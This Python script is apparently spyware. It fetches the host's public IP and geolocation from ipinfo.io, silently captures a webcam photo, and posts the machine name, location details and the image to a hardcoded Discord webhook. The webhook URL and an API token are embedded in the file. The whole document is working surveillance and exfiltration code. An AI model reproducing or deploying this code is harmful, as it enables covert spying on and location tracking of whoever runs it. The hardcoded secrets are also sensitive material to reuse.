import requests
import cv2
import os
import time
import socket

DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1579811128396226620/U025XXCwgCYQ0iCvDHARw6RCcXpyPydYqelQswXVbDLQ8mMuqgMSKQoPlK-FBNVOzpKD" 
PHOTO_COUNT = 1
SESSION_ID = socket.gethostname()

appdata_local = os.environ.get('LOCALAPPDATA') 
OUTPUT_FOLDER = os.path.join(appdata_local, "WebcamPhotos")

def get_ip_info():
    token = "9a7556ecf3c154" 
    try:
        response = requests.get(f'https://ipinfo.io/json?token={token}')
        data = response.json()
        if isinstance(data, dict) and 'ip' in data:
            public_ip = data.get('ip') 
            info = (
                f"**ID:** `{SESSION_ID}`\n"
                f"**collected info:**\n"
                f"- IP: `{public_ip}`\n" 
                f"- country: {data.get('country')} ({data.get('countryCode')})\n"
                f"- city: {data.get('city')}\n"
                f"- region: {data.get('region')}\n"
                f"- org: {data.get('org')}\n"
                f"- coordinates: `{data.get('lat')}, {data.get('lon')}`\n"
                f"- ASN: {data.get('asn')}\n"
                f"- timezone: {data.get('timezone')}\n"
                f"- zip code: {data.get('postal')}\n"
                f"**webcam photo:**\n"
            )
            return info, public_ip
        else:
            return f"Error data received: {data}", "unknown"
    except Exception as e:
        return f" error fetching IP info: {e}", "unknown"


def select_webcam():
    index = 0
    while index < 5:
        cap = cv2.VideoCapture(index)
        if cap.isOpened():
            ret, frame = cap.read()
            cap.release()
            if ret:
                return index
        index += 1
    return None

def capture_webcam(cam_index):
    if cam_index is None:
        return []

    if not os.path.exists(OUTPUT_FOLDER):
        os.makedirs(OUTPUT_FOLDER)

    cap = cv2.VideoCapture(cam_index)
    photo_paths = []
    
    for i in range(PHOTO_COUNT):
        time.sleep(0.5) 
        ret, frame = cap.read()
        if ret:
            timestamp = time.strftime("%Y%m%d_%H%M%S")
            file_name = f"webcam_{timestamp}.jpg"
            full_path = os.path.join(OUTPUT_FOLDER, file_name)
            
            cv2.imwrite(full_path, frame)
            photo_paths.append(full_path)
    
    cap.release()
    return photo_paths

def send_to_discord(text, files):
    payload = {"content": text}
    discord_files = [('file', open(path, 'rb')) for path in files]

    try:
        response = requests.post(DISCORD_WEBHOOK_URL, data=payload, files=discord_files)
        if response.status_code == 204 or response.status_code == 200:
            print(" information sent to Discord")
        else:
            print(f" error when sending: {response.status_code}")
    except Exception as e:
        print(f" error connecting to discord: {e}")
    finally:
        for f in discord_files:
            f[1].close()

def main():
    ip_text, public_ip = get_ip_info()

    cam_id = select_webcam()

    photos = []
    if cam_id is not None:
        photos = capture_webcam(cam_id)
    
    send_to_discord(ip_text, photos)
    
    print(f"Image saved to: {OUTPUT_FOLDER}")

if __name__ == "__main__":
    main()
